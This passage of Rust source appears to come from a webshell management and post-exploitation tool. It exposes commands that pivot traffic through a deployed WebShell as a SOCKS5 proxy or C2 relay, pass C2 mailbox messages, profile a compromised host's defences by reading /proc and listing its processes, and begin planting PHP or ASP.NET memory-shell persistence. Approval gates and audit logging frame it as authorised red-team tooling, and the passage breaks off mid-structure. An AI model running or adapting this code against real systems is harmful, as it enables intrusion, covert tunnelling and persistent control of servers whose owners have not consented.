    window_ms: Option<u64>,
    allowed_cidrs: Option<Vec<String>>,
    denied_cidrs: Option<Vec<String>>,
    username: Option<String>,
    password: Option<String>,
    bind_host: Option<String>,
    auth_max_failures: Option<u32>,
    auth_window_secs: Option<u64>,
    auth_lockout_secs: Option<u64>,
    auth_username_max_failures: Option<u32>,
    auth_backoff_base_ms: Option<u64>,
    auth_backoff_max_ms: Option<u64>,
    auth_global_max_failures: Option<u32>,
    bind_allowed_cidrs: Option<Vec<String>>,
    bind_denied_cidrs: Option<Vec<String>>,
    bind_port_min: Option<u16>,
    bind_port_max: Option<u16>,
    bind_idle_timeout_secs: Option<u64>,
    bind_max_pending_peers: Option<u32>,
    bind_candidate_timeout_secs: Option<u64>,
    udp_idle_timeout_secs: Option<u64>,
    udp_target_idle_timeout_secs: Option<u64>,
    udp_max_targets: Option<u32>,
    dns_cache_ttl_secs: Option<u64>,
    dns_negative_cache_ttl_secs: Option<u64>,
    dns_prefer: Option<String>,
    dns_round_robin: Option<bool>,
    auto_rebind: Option<bool>,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    let audit_app = app.clone();
    blocking(app, move |state| {
        let defaults = crate::tunnel::socks5::Socks5Options::default();
        let options = crate::tunnel::socks5::Socks5Options {
            bind: bind.unwrap_or_else(|| crate::tunnel::socks5::DEFAULT_SOCKS_BIND.to_string()),
            window_ms: window_ms.unwrap_or(crate::tunnel::webshell::DEFAULT_PULL_WINDOW_MS),
            allowed_cidrs: allowed_cidrs.unwrap_or_default(),
            denied_cidrs: denied_cidrs.unwrap_or_default(),
            username,
            password,
            bind_host: bind_host.unwrap_or_else(|| "127.0.0.1".to_string()),
            auth_max_failures: auth_max_failures.unwrap_or(defaults.auth_max_failures),
            auth_window_secs: auth_window_secs.unwrap_or(defaults.auth_window_secs),
            auth_lockout_secs: auth_lockout_secs.unwrap_or(defaults.auth_lockout_secs),
            auth_username_max_failures: auth_username_max_failures
                .unwrap_or(defaults.auth_username_max_failures),
            auth_backoff_base_ms: auth_backoff_base_ms.unwrap_or(defaults.auth_backoff_base_ms),
            auth_backoff_max_ms: auth_backoff_max_ms.unwrap_or(defaults.auth_backoff_max_ms),
            auth_global_max_failures: auth_global_max_failures
                .unwrap_or(defaults.auth_global_max_failures),
            bind_allowed_cidrs: bind_allowed_cidrs.unwrap_or_default(),
            bind_denied_cidrs: bind_denied_cidrs.unwrap_or_default(),
            bind_port_min,
            bind_port_max,
            bind_idle_timeout_secs: bind_idle_timeout_secs
                .unwrap_or(defaults.bind_idle_timeout_secs),
            bind_max_pending_peers: bind_max_pending_peers
                .unwrap_or(defaults.bind_max_pending_peers),
            bind_candidate_timeout_secs: bind_candidate_timeout_secs
                .unwrap_or(defaults.bind_candidate_timeout_secs),
            udp_idle_timeout_secs: udp_idle_timeout_secs
                .unwrap_or(defaults.udp_idle_timeout_secs),
            udp_target_idle_timeout_secs: udp_target_idle_timeout_secs
                .unwrap_or(defaults.udp_target_idle_timeout_secs),
            udp_max_targets: udp_max_targets.unwrap_or(defaults.udp_max_targets),
            dns_cache_ttl_secs: dns_cache_ttl_secs.unwrap_or(defaults.dns_cache_ttl_secs),
            dns_negative_cache_ttl_secs: dns_negative_cache_ttl_secs
                .unwrap_or(defaults.dns_negative_cache_ttl_secs),
            dns_prefer: dns_prefer.unwrap_or(defaults.dns_prefer),
            dns_round_robin: dns_round_robin.unwrap_or(defaults.dns_round_robin),
            auto_rebind: auto_rebind.unwrap_or(defaults.auto_rebind),
        };
        let gate = policy::GateRequest::new(
            "tunnel.socks_start",
            policy::Caller::Human,
            serde_json::json!({
                "tunnel_id": tunnel_id,
                "bind": options.bind,
                "window_ms": options.window_ms,
                "allowed_cidrs": options.allowed_cidrs,
                "denied_cidrs": options.denied_cidrs,
                "auto_rebind": options.auto_rebind,
            }),
        );
        policy::run(state, gate, || {
            {
                let servers = state
                    .tunnel_socks
                    .lock()
                    .map_err(|_| "SOCKS5 注册表锁异常".to_string())?;
                if let Some((existing_id, existing)) = servers
                    .iter()
                    .find(|(_, server)| server.tunnel_id() == tunnel_id)
                {
                    return Err(format!(
                        "该隧道已启动本地 SOCKS5 入口：{existing_id}（{}）",
                        existing.local_addr()
                    ));
                }
            }
            {
                let relays = state
                    .tunnel_c2
                    .lock()
                    .map_err(|_| "C2 中继注册表锁异常".to_string())?;
                if let Some((existing_id, existing)) = relays
                    .iter()
                    .find(|(_, relay)| relay.tunnel_id() == tunnel_id)
                {
                    return Err(format!(
                        "该隧道正在运行 C2 中继：{existing_id}（{}）",
                        existing.local_addr()
                    ));
                }
            }
            let client = crate::tunnel::carrier_client(state, &tunnel_id)?
                .ok_or_else(|| format!("隧道 {tunnel_id} 未部署 WebShell 载体"))?;
            let id = uuid::Uuid::new_v4().to_string();
            let audit_sink: crate::tunnel::socks5::SocksAuditSink = {
                let audit_app = audit_app.clone();
                let socks_id = id.clone();
                std::sync::Arc::new(move |alert: crate::tunnel::socks5::SocksAuditAlert| {
                    let (action, outcome) = match alert.kind {
                        crate::tunnel::socks5::SocksAuditKind::AuthFailed => {
                            ("tunnel.socks.auth_failed", "failed")
                        }
                        crate::tunnel::socks5::SocksAuditKind::AuthLockout => {
                            ("tunnel.socks.auth_lockout", "alert")
                        }
                    };
                    let scope = match alert.scope {
                        crate::tunnel::socks5::SocksAuditScope::Ip => "ip",
                        crate::tunnel::socks5::SocksAuditScope::Username => "username",
                        crate::tunnel::socks5::SocksAuditScope::Global => "global",
                    };
                    let detail = format!(
                        "socks={} tunnel={} scope={} source={} username={} attempts={}/{} lockout={}s {}",
                        socks_id,
                        alert.tunnel_id,
                        scope,
                        alert.source,
                        alert.username.as_deref().unwrap_or("-"),
                        alert.attempts,
                        alert.max_attempts,
                        alert.lockout_secs,
                        alert.message
                    );
                    let app_state = audit_app.state::<AppState>();
                    if let Ok(database) = app_state.database.lock() {
                        let _ = database.record_audit(None, None, action, outcome, &detail);
                    }
                    let _ = audit_app.emit(
                        "dosword://audit-alert",
                        serde_json::json!({
                            "action": action,
                            "outcome": outcome,
                            "message": alert.message,
                            "source": alert.source,
                            "username": alert.username,
                            "scope": scope,
                            "detail": detail,
                            "tunnelId": alert.tunnel_id,
                            "socksId": socks_id,
                            "attempts": alert.attempts,
                            "maxAttempts": alert.max_attempts,
                            "lockoutSecs": alert.lockout_secs,
                        }),
                    );
                })
            };
            let server = crate::tunnel::socks5::Socks5TunnelServer::start_with_audit(
                tunnel_id.clone(),
                client,
                options.clone(),
                Some(audit_sink),
            )?;
            let local_addr = server.local_addr().to_string();
            let port = server.port();
            {
                let mut servers = state
                    .tunnel_socks
                    .lock()
                    .map_err(|_| "SOCKS5 注册表锁异常".to_string())?;
                if let Some((existing_id, existing)) = servers
                    .iter()
                    .find(|(_, server)| server.tunnel_id() == tunnel_id)
                {
                    server.stop();
                    return Err(format!(
                        "该隧道已启动本地 SOCKS5 入口：{existing_id}（{}）",
                        existing.local_addr()
                    ));
                }
                servers.insert(id.clone(), server);
            }
            if let Ok(database) = state.database.lock() {
                let _ = database.record_audit(
                    None,
                    None,
                    "tunnel.socks.start",
                    "success",
                    &format!("id={id} tunnel={tunnel_id} addr={local_addr}"),
                );
            }
            Ok(serde_json::json!({
                "id": id,
                "tunnelId": tunnel_id,
                "localAddr": local_addr,
                "port": port,
            }))
        })
    })
    .await
}

/// 停止指定的本地 SOCKS5 入口并记录审计。
#[tauri::command]
pub async fn tunnel_socks_stop(id: String, app: AppHandle) -> Result<(), String> {
    blocking(app, move |state| {
        let server = {
            let mut servers = state
                .tunnel_socks
                .lock()
                .map_err(|_| "SOCKS5 注册表锁异常".to_string())?;
            servers
                .remove(&id)
                .ok_or_else(|| format!("本地 SOCKS5 实例不存在：{id}"))?
        };
        server.stop();
        let tunnel_id = server.tunnel_id().to_string();
        if let Ok(database) = state.database.lock() {
            let _ = database.record_audit(
                None,
                None,
                "tunnel.socks.stop",
                "success",
                &format!("id={id} tunnel={tunnel_id}"),
            );
        }
        Ok(())
    })
    .await
}

/// 手工解除 SOCKS5 认证失败锁定（`source_ip` / `username` 为空时解除该维度全部或全部）。
#[tauri::command]
pub async fn tunnel_socks_unlock(
    id: String,
    source_ip: Option<String>,
    username: Option<String>,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let ip = match source_ip.as_deref().map(str::trim).filter(|value| !value.is_empty()) {
            Some(text) => Some(
                text.parse::<std::net::IpAddr>()
                    .map_err(|_| format!("sourceIp 不是合法 IP：{text}"))?,
            ),
            None => None,
        };
        let username = username.filter(|value| !value.is_empty());
        let (tunnel_id, counts, locks) = {
            let servers = state
                .tunnel_socks
                .lock()
                .map_err(|_| "SOCKS5 注册表锁异常".to_string())?;
            let server = servers
                .get(&id)
                .ok_or_else(|| format!("本地 SOCKS5 实例不存在：{id}"))?;
            let tunnel_id = server.tunnel_id().to_string();
            let counts = server.unlock_auth(ip, username.as_deref());
            let locks = server.auth_locks();
            (tunnel_id, counts, locks)
        };
        if let Ok(database) = state.database.lock() {
            let _ = database.record_audit(
                None,
                None,
                "tunnel.socks.unlock",
                "success",
                &format!(
                    "id={id} tunnel={tunnel_id} sourceIp={} username={} unlockedIps={} unlockedUsernames={} unlockedGlobal={}",
                    ip.map(|ip| ip.to_string()).unwrap_or_else(|| "*".to_string()),
                    username.as_deref().unwrap_or("*"),
                    counts.ips,
                    counts.usernames,
                    counts.global
                ),
            );
        }
        Ok(serde_json::json!({
            "id": id,
            "tunnelId": tunnel_id,
            "unlockedIps": counts.ips,
            "unlockedUsernames": counts.usernames,
            "unlockedGlobal": counts.global,
            "locks": locks,
        }))
    })
    .await
}

/// 列出当前本地 SOCKS5 入口。
#[tauri::command]
pub async fn tunnel_socks_list(app: AppHandle) -> Result<Vec<serde_json::Value>, String> {
    blocking(app, |state| {
        let servers = state
            .tunnel_socks
            .lock()
            .map_err(|_| "SOCKS5 注册表锁异常".to_string())?;
        Ok(servers
            .iter()
            .map(|(id, server)| {
                serde_json::json!({
                    "id": id,
                    "tunnelId": server.tunnel_id(),
                    "localAddr": server.local_addr(),
                    "port": server.port(),
                    "locks": server.auth_locks(),
                })
            })
            .collect())
    })
    .await
}

/// 启动绑定到某条隧道的本地透明 TCP C2 中继（固定目标，仅回环监听）。
#[allow(clippy::too_many_arguments)] // Tauri IPC 参数是扁平命名参数，无法收进结构体
#[tauri::command]
pub async fn tunnel_c2_relay_start(
    tunnel_id: String,
    target: String,
    bind: Option<String>,
    window_ms: Option<u64>,
    idle_timeout_secs: Option<u64>,
    allowed_cidrs: Option<Vec<String>>,
    denied_cidrs: Option<Vec<String>>,
    auto_rebind: Option<bool>,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let (host, _port) = crate::tunnel::c2::parse_host_port(&target)?;
        let gate = policy::GateRequest::new(
            "tunnel.c2_relay_start",
            policy::Caller::Human,
            serde_json::json!({
                "tunnel_id": tunnel_id,
                "target": target,
                "bind": bind,
                "window_ms": window_ms,
                "idle_timeout_secs": idle_timeout_secs,
                "allowed_cidrs": allowed_cidrs,
                "denied_cidrs": denied_cidrs,
                "auto_rebind": auto_rebind,
            }),
        )
        .target(&host);
        policy::run(state, gate, || {
            {
                let servers = state
                    .tunnel_socks
                    .lock()
                    .map_err(|_| "SOCKS5 注册表锁异常".to_string())?;
                if servers
                    .values()
                    .any(|server| server.tunnel_id() == tunnel_id)
                {
                    return Err(
                        "该隧道正在运行本地 SOCKS5 入口，请先停止后再启动 C2 中继".to_string()
                    );
                }
            }
            {
                let relays = state
                    .tunnel_c2
                    .lock()
                    .map_err(|_| "C2 中继注册表锁异常".to_string())?;
                if let Some((existing_id, existing)) = relays
                    .iter()
                    .find(|(_, relay)| relay.tunnel_id() == tunnel_id)
                {
                    return Err(format!(
                        "该隧道已启动 C2 中继：{existing_id}（{}）",
                        existing.local_addr()
                    ));
                }
            }
            let client = crate::tunnel::carrier_client(state, &tunnel_id)?
                .ok_or_else(|| format!("隧道 {tunnel_id} 未部署 WebShell 载体"))?;
            let options = crate::tunnel::socks5::TransparentRelayOptions {
                bind: bind.unwrap_or_else(|| "127.0.0.1:0".to_string()),
                target: target.clone(),
                window_ms: window_ms.unwrap_or(crate::tunnel::webshell::DEFAULT_PULL_WINDOW_MS),
                idle_timeout_secs: idle_timeout_secs.unwrap_or(300),
                allowed_cidrs: allowed_cidrs.unwrap_or_default(),
                denied_cidrs: denied_cidrs.unwrap_or_default(),
                auto_rebind: auto_rebind.unwrap_or(false),
            };
            let relay = crate::tunnel::socks5::TransparentTcpRelay::start(
                tunnel_id.clone(),
                client,
                options,
            )?;
            let id = uuid::Uuid::new_v4().to_string();
            let local_addr = relay.local_addr().to_string();
            let port = relay.port();
            let resolved_target = relay.target().to_string();
            {
                let mut relays = state
                    .tunnel_c2
                    .lock()
                    .map_err(|_| "C2 中继注册表锁异常".to_string())?;
                relays.insert(id.clone(), relay);
            }
            if let Ok(database) = state.database.lock() {
                let _ = database.record_audit(
                    None,
                    None,
                    "tunnel.c2.relay_start",
                    "success",
                    &format!(
                        "id={id} tunnel={tunnel_id} addr={local_addr} target={resolved_target}"
                    ),
                );
            }
            Ok(serde_json::json!({
                "id": id,
                "tunnelId": tunnel_id,
                "localAddr": local_addr,
                "port": port,
                "target": resolved_target,
            }))
        })
    })
    .await
}

/// 停止指定的 C2 透明中继并记录审计。
#[tauri::command]
pub async fn tunnel_c2_relay_stop(id: String, app: AppHandle) -> Result<(), String> {
    blocking(app, move |state| {
        let relay = {
            let mut relays = state
                .tunnel_c2
                .lock()
                .map_err(|_| "C2 中继注册表锁异常".to_string())?;
            relays
                .remove(&id)
                .ok_or_else(|| format!("C2 中继不存在：{id}"))?
        };
        relay.stop();
        let tunnel_id = relay.tunnel_id().to_string();
        if let Ok(database) = state.database.lock() {
            let _ = database.record_audit(
                None,
                None,
                "tunnel.c2.relay_stop",
                "success",
                &format!("id={id} tunnel={tunnel_id}"),
            );
        }
        Ok(())
    })
    .await
}

/// 列出当前本地 C2 透明中继。
#[tauri::command]
pub async fn tunnel_c2_relay_list(app: AppHandle) -> Result<Vec<serde_json::Value>, String> {
    blocking(app, |state| {
        let relays = state
            .tunnel_c2
            .lock()
            .map_err(|_| "C2 中继注册表锁异常".to_string())?;
        Ok(relays
            .iter()
            .map(|(id, relay)| {
                serde_json::json!({
                    "id": id,
                    "tunnelId": relay.tunnel_id(),
                    "localAddr": relay.local_addr(),
                    "port": relay.port(),
                    "target": relay.target(),
                })
            })
            .collect())
    })
    .await
}

/// C2 邮箱：投递一条不透明消息（Base64 传入）。
#[tauri::command]
pub async fn tunnel_c2_mailbox_put(
    tunnel_id: String,
    payload_b64: String,
    auto_rebind: Option<bool>,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    let input = base64::engine::general_purpose::STANDARD
        .decode(payload_b64.trim())
        .map_err(|error| format!("C2 消息 Base64 解码失败：{error}"))?;
    let size = input.len();
    blocking(app, move |state| {
        let gate = policy::GateRequest::new(
            "tunnel.c2_mailbox_put",
            policy::Caller::Human,
            serde_json::json!({
                "tunnel_id": tunnel_id,
                "bytes": size,
                "auto_rebind": auto_rebind,
            }),
        );
        policy::run(state, gate, || {
            let client = crate::tunnel::carrier_client(state, &tunnel_id)?
                .ok_or_else(|| format!("隧道 {tunnel_id} 未部署 WebShell 载体"))?;
            let id = client.c2_mailbox_put_with_policy(&input, auto_rebind)?;
            Ok(serde_json::json!({
                "tunnelId": tunnel_id,
                "id": id,
                "bytes": size,
            }))
        })
    })
    .await
}

/// C2 邮箱：拉取 `id > after_id` 的新消息（返回 Base64 载荷，不自动确认）。
#[tauri::command]
pub async fn tunnel_c2_mailbox_get(
    tunnel_id: String,
    after_id: Option<u64>,
    limit: Option<u32>,
    auto_rebind: Option<bool>,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    let after = after_id.unwrap_or(0);
    blocking(app, move |state| {
        let gate = policy::GateRequest::new(
            "tunnel.c2_mailbox_get",
            policy::Caller::Human,
            serde_json::json!({
                "tunnel_id": tunnel_id,
                "after_id": after,
                "limit": limit,
                "auto_rebind": auto_rebind,
            }),
        );
        policy::run(state, gate, || {
            let client = crate::tunnel::carrier_client(state, &tunnel_id)?
                .ok_or_else(|| format!("隧道 {tunnel_id} 未部署 WebShell 载体"))?;
            let batch = client.c2_mailbox_get_with_policy(
                after,
                limit.unwrap_or(crate::tunnel::c2::DEFAULT_C2_POLL_LIMIT),
                auto_rebind,
            )?;
            let messages: Vec<serde_json::Value> = batch
                .messages
                .iter()
                .map(|message| {
                    serde_json::json!({
                        "id": message.id,
                        "dataB64": base64::engine::general_purpose::STANDARD.encode(&message.data),
                    })
                })
                .collect();
            Ok(serde_json::json!({
                "tunnelId": tunnel_id,
                "messages": messages,
                "nextId": batch.next_id,
            }))
        })
    })
    .await
}

/// C2 邮箱：清空消息（保留单调递增 id 计数）。
#[tauri::command]
pub async fn tunnel_c2_mailbox_clear(
    tunnel_id: String,
    auto_rebind: Option<bool>,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let gate = policy::GateRequest::new(
            "tunnel.c2_mailbox_clear",
            policy::Caller::Human,
            serde_json::json!({ "tunnel_id": tunnel_id, "auto_rebind": auto_rebind }),
        );
        policy::run(state, gate, || {
            let client = crate::tunnel::carrier_client(state, &tunnel_id)?
                .ok_or_else(|| format!("隧道 {tunnel_id} 未部署 WebShell 载体"))?;
            client.c2_mailbox_clear_with_policy(auto_rebind)?;
            Ok(serde_json::json!({
                "tunnelId": tunnel_id,
                "ok": true,
            }))
        })
    })
    .await
}

/// 经已部署的真实 WebShell 载体完成一次请求-响应转发（目标为 `host:port`，
/// 请求/响应载荷为 Base64）。目标经策略网关 `tunnel.forward` 校验。
#[tauri::command]
pub async fn tunnel_forward_once(
    tunnel_id: String,
    target: String,
    payload_b64: String,
    max_ms: Option<u64>,
    auto_rebind: Option<bool>,
    app: AppHandle,
) -> Result<String, String> {
    let input = base64::engine::general_purpose::STANDARD
        .decode(payload_b64.trim())
        .map_err(|error| format!("请求载荷 Base64 解码失败：{error}"))?;
    blocking(app, move |state| {
        let output = crate::tunnel::forward_once_with_policy(
            state,
            &tunnel_id,
            &target,
            &input,
            max_ms.unwrap_or(crate::tunnel::webshell::DEFAULT_PULL_WINDOW_MS),
            auto_rebind,
        )?;
        Ok(base64::engine::general_purpose::STANDARD.encode(output))
    })
    .await
}

// ---------------------------------------------------------------------------
// P3 强类型原语统一入口（ops::invoke / 异步任务票据）
// ---------------------------------------------------------------------------

/// P3 强类型原语统一入口：同步返回 `OpEnvelope`；`asyncExec=true` 时入队并返回
/// `job_id`（用 `opInvoke` 调 `job.status` / `job.cancel` 轮询与取消）。
/// 最近异步任务列表（底栏「异步任务」抽屉用）。
#[tauri::command]
pub async fn op_job_list(
    limit: Option<u32>,
    app: AppHandle,
) -> Result<Vec<crate::ops::jobs::OpJob>, String> {
    blocking(app, move |state| {
        crate::ops::jobs::list_jobs(state, limit.unwrap_or(50))
    })
    .await
}

#[tauri::command]
pub async fn op_invoke(
    request: crate::ops::OpRequest,
    app: AppHandle,
) -> Result<crate::ops::OpEnvelope, String> {
    if request.async_exec && !matches!(request.op.as_str(), "job.status" | "job.cancel") {
        let app_for_job = app.clone();
        let job = {
            let state = app.state::<AppState>();
            let digest =
                policy::sha256_hex(&serde_json::to_string(&request.params).unwrap_or_default());
            let job = crate::ops::jobs::create_job(&state, &request.op, &digest)?;
            let _ = state.jobs.register(&job.id);
            job
        };
        let job_id = job.id.clone();
        let worker_job_id = job_id.clone();
        let mut inner = request;
        inner.async_exec = false;
        tauri::async_runtime::spawn_blocking(move || {
            let state = app_for_job.state::<AppState>();
            let _ = crate::ops::jobs::mark_running(&state, &worker_job_id);
            let cancel = state.jobs.flag(&worker_job_id);
            let envelope = crate::ops::invoke_with_cancel(&state, &inner, cancel.as_deref());
            let _ = crate::ops::jobs::finish(&state, &worker_job_id, &envelope);
        });
        return Ok(crate::ops::OpEnvelope::async_queued(&job_id));
    }
    blocking(app, move |state| Ok(crate::ops::invoke(state, &request))).await
}

// ---------------------------------------------------------------------------
// P2 防御画像探针
// ---------------------------------------------------------------------------

/// 把协议原生 read_file / list_dir 适配为画像探针的文本源（零子进程）。
struct SessionTextSource<'a> {
    protocol: &'a dyn Protocol,
    session: &'a dyn SessionState,
    settings: &'a AppSettings,
}

impl crate::profile::TargetTextSource for SessionTextSource<'_> {
    fn read_text(&mut self, path: &str) -> Option<String> {
        let bytes = self
            .protocol
            .read_file(self.session, path, self.settings)
            .ok()?;
        let limit = bytes.len().min(crate::profile::MAX_TEXT_BYTES);
        Some(String::from_utf8_lossy(&bytes[..limit]).into_owned())
    }

    fn list_dir(&mut self, path: &str) -> Vec<String> {
        self.protocol
            .list_dir(self.session, path, self.settings)
            .map(|listing| {
                listing
                    .entries
                    .into_iter()
                    .map(|entry| entry.name)
                    .collect()
            })
            .unwrap_or_default()
    }
}

/// 读取某 Shell 的当前防御画像（无画像返回 null）。
#[tauri::command]
pub async fn profile_get(
    shell_id: String,
    app: AppHandle,
) -> Result<Option<serde_json::Value>, String> {
    blocking(app, move |state| {
        let stored = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .defense_profile(&shell_id)
            .map_err(|error| error.to_string())?;
        Ok(stored.map(|item| serde_json::to_value(item.view()).unwrap_or(serde_json::Value::Null)))
    })
    .await
}

/// 列出全部已采集的防御画像（按收集时间倒序）。
#[tauri::command]
pub async fn profile_list(app: AppHandle) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let profiles = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .list_defense_profiles()
            .map_err(|error| error.to_string())?;
        let views: Vec<crate::profile::ProfileView> =
            profiles.iter().map(|item| item.view()).collect();
        serde_json::to_value(views).map_err(|error| error.to_string())
    })
    .await
}

/// 刷新目标防御画像。
///
/// - `T0`（默认）：协议探测回包派生，不额外发包；
/// - `T1`：经协议原生文件读采集 `/proc/self/*` 低敏视图；
/// - `T2`：主机全景（枚举 `/proc/<pid>/comm`），必须经策略网关审批。
#[tauri::command]
pub async fn profile_probe(
    session_id: String,
    tier: Option<String>,
    app: AppHandle,
) -> Result<crate::profile::ProfileView, String> {
    blocking(app, move |state| {
        let tier = match tier
            .as_deref()
            .map(str::trim)
            .filter(|value| !value.is_empty())
        {
            None => crate::profile::ProbeTier::T0,
            Some(value) => crate::profile::ProbeTier::parse(value)
                .ok_or_else(|| format!("未知画像层级：{value}（可选 T0 / T1 / T2）"))?,
        };
        let ctx = session_ctx(state, &session_id)?;
        let collected_at = || chrono::Utc::now().to_rfc3339();

        match tier {
            crate::profile::ProbeTier::T0 => {
                let probe = ctx
                    .protocol
                    .probe(&ctx.shell, &ctx.settings)
                    .map_err(|error| error.to_string())?;
                let stored = crate::profile::record_t0(
                    state,
                    &ctx.shell.id,
                    &ctx.shell.endpoint,
                    &ctx.shell.runtime,
                    &probe,
                )?;
                Ok(stored.view())
            }
            crate::profile::ProbeTier::T1 => {
                let gate = session_gate(
                    "profile.collect.t1",
                    policy::Caller::Human,
                    &ctx,
                    serde_json::json!({ "tier": "T1" }),
                );
                policy::run(state, gate, || {
                    let probe = ctx
                        .protocol
                        .probe(&ctx.shell, &ctx.settings)
                        .map_err(|error| error.to_string())?;
                    let snapshot = with_session(state, &session_id, |session| {
                        let mut source = SessionTextSource {
                            protocol: ctx.protocol,
                            session,
                            settings: &ctx.settings,
                        };
                        Ok(crate::profile::collect_t1(&mut source))
                    })?;
                    let profile = crate::profile::derive_profile(
                        &ctx.shell.runtime,
                        Some(&probe),
                        Some(&snapshot),
                        None,
                        crate::profile::ProbeTier::T1,
                        collected_at(),
                    );
                    let stored = crate::profile::store_profile(
                        state,
                        &ctx.shell.id,
                        &ctx.shell.endpoint,
                        profile,
                        crate::profile::DEFAULT_TTL_SECS,
                    )?;
                    Ok(stored.view())
                })
            }
            crate::profile::ProbeTier::T2 => {
                let gate = session_gate(
                    "profile.collect.t2",
                    policy::Caller::Human,
                    &ctx,
                    serde_json::json!({ "tier": "T2" }),
                );
                policy::run(state, gate, || {
                    let probe = ctx
                        .protocol
                        .probe(&ctx.shell, &ctx.settings)
                        .map_err(|error| error.to_string())?;
                    let snapshot = with_session(state, &session_id, |session| {
                        let mut source = SessionTextSource {
                            protocol: ctx.protocol,
                            session,
                            settings: &ctx.settings,
                        };
                        Ok(crate::profile::collect_t2(&mut source))
                    })?;
                    let profile = crate::profile::derive_profile(
                        &ctx.shell.runtime,
                        Some(&probe),
                        None,
                        Some(&snapshot),
                        crate::profile::ProbeTier::T2,
                        collected_at(),
                    );
                    let stored = crate::profile::store_profile(
                        state,
                        &ctx.shell.id,
                        &ctx.shell.endpoint,
                        profile,
                        crate::profile::DEFAULT_TTL_SECS,
                    )?;
                    Ok(stored.view())
                })
            }
        }
    })
    .await
}

/// 手动切换策略网关熔断状态（解除欺骗分触发的 FROZEN 等）。
#[tauri::command]
pub async fn policy_set_circuit(
    circuit: String,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    let state = app.state::<AppState>();
    let parsed = match circuit.trim().to_ascii_uppercase().as_str() {
        "NORMAL" => policy::CircuitState::Normal,
        "DEGRADED" => policy::CircuitState::Degraded,
        "FROZEN" => policy::CircuitState::Frozen,
        other => {
            return Err(format!(
                "未知熔断状态：{other}（可选 NORMAL / DEGRADED / FROZEN）"
            ));
        }
    };
    state.policy.set_circuit(parsed);
    audit(
        &state,
        "system",
        None,
        "policy.circuit",
        "success",
        &format!("熔断状态切换：{}", circuit.trim().to_ascii_uppercase()),
    );
    Ok(serde_json::json!({ "circuitState": parsed }))
}

// ---------------------------------------------------------------------------
// P1 策略网关与哈希链账本（只读查询 / 统一审批队列）
// ---------------------------------------------------------------------------

/// 策略网关状态（策略包 / 版本 / 熔断状态 / 待审批数）。
#[tauri::command]
pub async fn policy_status(app: AppHandle) -> Result<serde_json::Value, String> {
    let state = app.state::<AppState>();
    Ok(serde_json::json!({
        "bundle": state.policy.bundle_name(),
        "version": state.policy.version(),
        "circuitState": state.policy.circuit_state(),
        "pendingApprovals": state.policy.pending_approvals().len(),
    }))
}

/// 统一审批队列（GUI / MCP / Playbook 共用）。
#[tauri::command]
pub async fn policy_pending_approvals(
    app: AppHandle,
) -> Result<Vec<policy::PolicyApproval>, String> {
    let state = app.state::<AppState>();
    Ok(state.policy.pending_approvals())
}

/// 批准或拒绝一个策略审批票据（批准后绑定 op + target + 参数摘要，一次性消费）。
#[tauri::command]
pub async fn policy_resolve_approval(
    id: String,
    approve: bool,
    reason: Option<String>,
    app: AppHandle,
) -> Result<policy::PolicyApproval, String> {
    let state = app.state::<AppState>();
    let (record, approved) = state.policy.resolve_approval(&id, approve)?;
    let reason = reason.unwrap_or_default();
    let reason: String = reason.trim().chars().take(500).collect();
    let reason_note = if reason.is_empty() {
        String::new()
    } else if approved {
        format!("｜Break-Glass 理由：{reason}")
    } else {
        format!("｜拒绝理由：{reason}")
    };
    audit(
        &state,
        "system",
        None,
        "policy.approval",
        if approved { "success" } else { "denied" },
        &format!(
            "策略操作{}：{}｜{}{}",
            if approved { "已批准" } else { "已拒绝" },
            record.op,
            record.summary,
            reason_note
        ),
    );
    Ok(record)
}

/// 最近 N 条账本记录（默认 100，按 seq 降序）。
#[tauri::command]
pub async fn ledger_list(limit: Option<u32>, app: AppHandle) -> Result<serde_json::Value, String> {
    let state = app.state::<AppState>();
    let database = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())?;
    let entries = database
        .ledger_entries_desc(limit.unwrap_or(100))
        .map_err(|error| error.to_string())?;
    serde_json::to_value(entries).map_err(|error| error.to_string())
}

/// 校验哈希链完整性（序号连续 + prev_hash 衔接 + entry_hash 可重算）。
#[tauri::command]
pub async fn ledger_verify(app: AppHandle) -> Result<serde_json::Value, String> {
    let state = app.state::<AppState>();
    let database = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())?;
    let result = crate::ledger::verify(&database)?;
    serde_json::to_value(result).map_err(|error| error.to_string())
}

// ---------------------------------------------------------------------------
// 命令层测试：直接构造 AppState（内存库 + 会话管理器 + 内置协议），
// 验证统一流程：会话上下文解析、授权门、锁外执行。
// ---------------------------------------------------------------------------

// ---------------------------------------------------------------------------
// 内存马（后渗透）。所有会改变目标状态的路径都必须：授权门 → 审计 → 可卸载。
// 两种形态：
//   php_user_ini —— 写 .user.ini + 载荷文件（持久，需卸载；有 cache_ttl 延迟）
//   php_fcgi     —— 直连 FPM 逐请求执行（零落盘、无延迟、无残留需清理）
// ---------------------------------------------------------------------------

/// 查询当前目标支持的内存马形态。
#[tauri::command]
pub async fn memshell_capabilities(
    session_id: String,
    app: AppHandle,
) -> Result<Vec<MemshellCapability>, String> {
    blocking(app, move |state| {
        let info = {
            let mut sessions = state
                .sessions
                .lock()
                .map_err(|_| "会话锁异常".to_string())?;
            sessions.get_mut(&session_id)?.info.clone()
        };
        let verdict = crate::memshell::php_user_ini_preconditions(&info);
        let aspx_verdict = crate::memshell::aspx::preconditions(&info);
        Ok(vec![
            MemshellCapability {
                kind: crate::memshell::KIND_PHP_USER_INI.to_string(),
                runtime: "php".to_string(),
                feasible: verdict.is_ok(),
                reason: verdict.err(),
            },
            // FPM 直连不依赖目标 SAPI 配置，但要求客户端能连到 FPM 端口；
            // 可达性由安装时的 ping 实测，这里不做网络探测。
            MemshellCapability {
                kind: crate::memshell::KIND_PHP_FCGI.to_string(),
                runtime: "php".to_string(),
                feasible: true,
                reason: None,
            },
            // ASP.NET：文件型持久化（非内存马），仅在 ASP.NET/IIS 目标上有意义
            MemshellCapability {
